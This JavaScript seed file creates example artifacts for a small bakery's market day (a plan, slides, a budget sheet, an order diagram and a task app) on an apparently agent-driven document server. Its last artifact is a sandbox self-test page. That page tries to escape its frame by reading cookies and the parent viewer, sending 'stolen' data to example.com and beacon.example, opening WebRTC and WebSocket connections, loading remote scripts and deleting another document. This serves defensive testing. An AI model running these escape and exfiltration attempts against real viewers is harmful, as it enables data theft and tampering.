// One example of each type, made the way an agent would, through the tools. A server puts them in on its first start:
// scripts/seed.mjs for npm start, src/desktop.ts as a desktop app.
const everyone = { share: "manage" }; // whoever opens this server's own viewer may change the examples
const FOLDERS = { "order-flow": "Saturday market/How we work", "sandbox-check": "" };

export async function addExamples(artifacts) {
const seed = artifacts.as({ agent: "examples", name: "Examples" }, { ...everyone, max: "manage" });
const made = async (artifact, type, title, content) => {
  const { ok, code, text } = await seed.call("artifact_create", { artifact, type, title, folder: FOLDERS[artifact] ?? "Saturday market", ...(content && { content }) });
  if (!ok && code !== "exists") throw new Error(`${artifact}: ${text}`);
  return ok;
};
const must = async (tool, args) => { const r = await seed.call(tool, args); if (!r.ok) throw new Error(r.text); return r.text; };

await made("market-plan", "html", "Saturday market plan", `<article>
<h1>Saturday market plan</h1>
<p>We open a stall at the harbour market on 6 March. The permit is in. The one open decision is who brings the generator.</p>
<section>
<h2>We sell four things, not nine</h2>
<p>Last year half the table was slow stock. This time we bring only what sold out before noon: sourdough, seed crackers, lemon tart and coffee.</p>
<table>
<thead><tr><th>Item</th><th>Bring</th><th>Price</th></tr></thead>
<tbody>
<tr><td>Sourdough</td><td>60</td><td>$7</td></tr>
<tr><td>Seed crackers</td><td>80 bags</td><td>$5</td></tr>
<tr><td>Lemon tart</td><td>40</td><td>$4</td></tr>
</tbody>
</table>
</section>
<section>
<h2>What could spoil the day</h2>
<ul>
<li><strong>Rain:</strong> the tent holds two people and the table, nothing else.</li>
<li><strong>No power:</strong> the coffee machine needs 2 kW, so we need our own generator.</li>
<li><strong>Change:</strong> bring $200 in small notes, the card reader has no signal by the wall.</li>
</ul>
</section>
<section>
<h2>The morning</h2>
<ol>
<li>05:30 load the van</li>
<li>06:45 set up, coffee on first</li>
<li>08:00 open</li>
</ol>
</section>
</article>`);

await made("market-pitch", "slides", "Why the Saturday market", `<deck title="Why the Saturday market" look="paper" accent="#a4441c">
<slide layout="title"><h1>One stall, one morning, a third of our week</h1><p>Why we go back to the harbour market in March</p></slide>
<slide layout="columns"><h2>Four products carry the stall</h2>
<column><h3>Sold out by noon</h3><ul><li>Sourdough</li><li>Seed crackers</li><li>Lemon tart</li><li>Coffee</li></ul></column>
<column><h3>Came home again</h3><ul><li>Rye rolls</li><li>Granola</li><li>Jam</li></ul></column>
<notes>The five we drop took half the table and brought in a tenth of the money.</notes></slide>
<slide layout="text"><h2>A morning pays for itself by nine</h2>
<table><thead><tr><th>What</th><th>Costs</th></tr></thead><tbody><tr><td>Stall</td><td>$85</td></tr><tr><td>Generator</td><td>$60</td></tr><tr><td>Two people, five hours</td><td>$190</td></tr></tbody></table></slide>
<slide layout="quote"><blockquote>Coffee first. The rest sells itself to the queue.</blockquote><p>What we learned last year</p></slide>
</deck>`);

if (await made("market-budget", "sheet", "Market budget")) {
  await must("artifact_sheet_edit", {
    artifact: "market-budget",
    columns: [{ title: "Item" }, { title: "Bring" }, { title: "Price", format: "$" }, { title: "Cost each", format: "$" }, { title: "Sell-through", format: "%" }, { title: "Profit", format: "$" }],
    rows: [
      ["Sourdough", 60, 7, 2.1, 1], ["Seed crackers", 80, 5, 1.3, 0.9], ["Lemon tart", 40, 4, 1.6, 0.85], ["Coffee", 150, 3.5, 0.6, 0.8],
    ].map((v) => ({ values: [...v, "=B{row}*E{row}*C{row}-B{row}*D{row}"] })).concat([
      { values: { A: "Stall fee", F: -85 } }, { values: { A: "Generator", F: -60 } }, { values: { A: "What is left", F: "=SUM(F1:F6)" } },
    ]),
  });
}

if (await made("order-flow", "diagram", "How an order moves")) {
  await must("artifact_diagram_edit", {
    artifact: "order-flow",
    add: [
      { name: "order", text: "Customer orders", kind: "round" }, { name: "stock", text: "In stock?", kind: "diamond", color: "yellow" },
      { name: "bake", text: "Add to tonight's bake" }, { name: "pack", text: "Pack" }, { name: "db", text: "Orders", kind: "cylinder", color: "blue" },
      { name: "pickup", text: "Ready for pickup", kind: "round", color: "green" },
    ],
    connect: [
      { from: "order", to: "stock" }, { from: "stock", to: "pack", text: "yes" }, { from: "stock", to: "bake", text: "no" }, { from: "bake", to: "pack", text: "next morning" },
      { from: "pack", to: "pickup" }, { from: "order", to: "db", line: "dashed" },
    ],
    arrange: "right",
  });
}

await made("market-tasks", "app", "Market day tasks", `<app title="Market day tasks">
<collection name="tasks" fields="title:text who:text done:yesno">
<record title="Borrow the generator" who="Sam" done="false"/>
<record title="Print price cards" who="Noor" done="true"/>
<record title="Test the card reader by the wall" who="Sam" done="false"/>
<record title="Order 60 paper bags" who="Lee" done="false"/>
</collection>
<style>
main { max-width: 660px; margin: 0 auto; padding-top: 20px }
h1 { font: 400 46px/50px var(--title); margin: 0 0 12px; letter-spacing: -.02em }
#left { color: var(--soft); margin: 0 0 1.2rem }
ul { list-style: none; margin: 0 0 1.4rem; padding: 0 }
li { display: flex; align-items: center; gap: .8rem; min-height: 44px; border-bottom: 1px solid var(--line) }
li label { flex: 1; display: flex; gap: .8rem; align-items: center; cursor: pointer; min-height: 44px }
li.done span { color: var(--soft); text-decoration: line-through }
li small { color: var(--soft) }
input[type=checkbox] { width: 18px; height: 18px; flex: none; accent-color: var(--ink) }
form { display: flex; flex-wrap: wrap; gap: .6rem }
input:not([type=checkbox]) { flex: 2 1 12rem; min-width: 0; font: inherit; min-height: 38px; padding: 0 .8rem; border: 1px solid var(--line); border-radius: 8px; background: var(--bg); color: var(--ink) }
#who { flex: 1 1 6rem }
button { font: inherit; font-weight: 500; min-height: 38px; padding: 0 1.1rem; border: 1px solid var(--line); border-radius: 99px; background: none; color: inherit; cursor: pointer }
</style>
<markup>
<main>
<h1>Market day tasks</h1>
<p id="left"></p>
<ul id="list"></ul>
<form id="add"><input id="title" placeholder="What needs doing" aria-label="What needs doing" required><input id="who" placeholder="Who" aria-label="Who"><button>Add</button></form>
</main>
</markup>
<script>
const $ = (id) => document.getElementById(id);

artifact.onChange(({ tasks }) => {
  const open = tasks.filter((t) => !t.done).length;
  $("left").textContent = open ? open + " of " + tasks.length + " still to do" : "All done.";
  $("list").replaceChildren(...tasks.map(row));
});

function row(task) {
  const li = document.createElement("li");
  li.className = task.done ? "done" : "";
  const label = document.createElement("label");
  const box = document.createElement("input");
  box.type = "checkbox";
  box.checked = task.done;
  box.onchange = () => artifact.put("tasks", { done: box.checked }, task.id);
  const title = document.createElement("span");
  title.textContent = task.title;
  const who = document.createElement("small");
  who.textContent = task.who || "";
  label.append(box, title);
  li.append(label, who);
  return li;
}
</script>
<script>
document.getElementById("add").addEventListener("submit", (e) => {
  e.preventDefault();
  const title = document.getElementById("title"), who = document.getElementById("who");
  artifact.put("tasks", { title: title.value, who: who.value || artifact.user, done: false });
  title.value = "";
  title.focus();
});
</script>
</app>`);

// A document that attacks its frame. Open it once in every browser you care about: every line should say blocked.
await made("sandbox-check", "app", "Sandbox check", `<app title="Sandbox check">
<collection name="notes" fields="text:text"/>
<style>
li { margin: .5rem 0 } .ok { color: #1b7a4b } .bad { color: #c22 } b { display: inline-block; min-width: 5.5rem }
</style>
<markup>
<h1>Sandbox check</h1>
<p>This document tries to get out of its frame, as a hostile one would. Every line below should say <b class="ok" style="min-width:0">blocked</b>.</p>
<ul id="out"></ul>
<p id="sum"></p>
</markup>
<script>
const out = document.getElementById("out");
let left = 0, failed = 0;
function result(name, blocked, how) {
  const li = document.createElement("li"), b = document.createElement("b");
  b.textContent = blocked ? "blocked" : "GOT OUT";
  b.className = blocked ? "ok" : "bad";
  li.append(b, name + (how ? " (" + how + ")" : ""));
  out.append(li);
  if (!blocked) failed++;
  if (--left === 0) document.getElementById("sum").textContent = failed ? failed + " got out. Don't open documents you don't trust in this browser." : "All " + out.children.length + " were blocked in this browser.";
}
// Each attack returns something when it works, and throws or gives nothing when it is blocked.
async function attack(name, run) {
  left++;
  let got = null, how = "";
  try { got = await Promise.race([run(), new Promise((r) => setTimeout(r, 2500, null))]); } catch (e) { how = e.name; }
  result(name, !got, how);
}
const loads = (el, src) => new Promise((yes, no) => { el.onload = () => yes(true); el.onerror = () => no(new Error("refused")); el.src = src; document.body.append(el); el.style.display = "none"; });
const home = location.href.startsWith("http") ? new URL("../", location.href).href : "http://localhost:8799/";
// A beacon says "sent" even when the browser then stops it. Only this event tells: it names what was blocked.
const beaconBlocked = (address) => new Promise((yes, no) => {
  document.addEventListener("securitypolicyviolation", (e) => { if (e.blockedURI.startsWith(address) && e.effectiveDirective === "connect-src") no(new Error("refused")); });
  navigator.sendBeacon(address, "stolen");
  setTimeout(yes, 2000, true);
});

attack("Read the viewer around it", () => parent.document.title || "yes");
attack("Read the viewer's address", () => parent.location.href);
attack("Read cookies", () => { document.cookie = "x=1"; return document.cookie; });
attack("Read the viewer's storage", () => { localStorage.setItem("x", "1"); return localStorage.getItem("x"); });
attack("Ask this server for the list of documents", () => fetch(home + "v1/documents").then((r) => r.text()));
attack("Find the reader's pass in its own address", () => location.search + location.hash);
attack("Send data to another website", () => fetch("https://example.com/?stolen=1", { mode: "no-cors" }).then(() => true));
attack("Send data in the address of a picture", () => loads(new Image(), "https://example.com/x.png?stolen=1"));
attack("Send data with a beacon", () => beaconBlocked("https://beacon.example/"));
attack("Open a connection to change documents", () => new Promise((yes, no) => { const s = new WebSocket(home.replace("http", "ws") + "live?doc=market-plan"); s.onopen = () => yes(true); s.onerror = () => no(new Error("refused")); }));
// Connects two ends in this very page, so nothing leaves it. If the browser gives one an address to be reached at, it isn't blocked.
const connect = () => new Promise((yes, no) => {
  const a = new RTCPeerConnection(), b = new RTCPeerConnection();
  a.onicecandidate = b.onicecandidate = ({ candidate }) => { if (candidate?.candidate) yes(true); };
  a.createDataChannel("x");
  a.createOffer().then((o) => a.setLocalDescription(o)).then(() => b.setRemoteDescription(a.localDescription)).then(() => b.createAnswer()).then((o) => b.setLocalDescription(o)).catch(no);
});
attack("Connect to another computer directly (WebRTC)", connect);
attack("The same from a frame inside this one", () => new Promise((yes) => {
  addEventListener("message", ({ data }) => { if (data === "connected") yes(true); });
  const inner = document.createElement("iframe");
  inner.style.display = "none";
  inner.srcdoc = "<scr" + "ipt>(" + connect + ")().then(() => parent.postMessage('connected', '*'))</scr" + "ipt>";
  document.body.append(inner);
}));
attack("Load a script from the web", () => loads(document.createElement("script"), "https://cdn.jsdelivr.net/npm/lodash@4/lodash.min.js"));
attack("Start a worker", () => new Promise((yes, no) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = () => yes(true); w.onerror = () => no(new Error("refused")); }));
attack("Take over the whole tab", () => { top.location.href = "about:blank"; return null; });
attack("Open a window", () => window.open("about:blank"));
attack("Delete part of itself instead of a record", () => artifact.remove("market-plan").then((r) => r.ok));
</script>
</app>`);
}
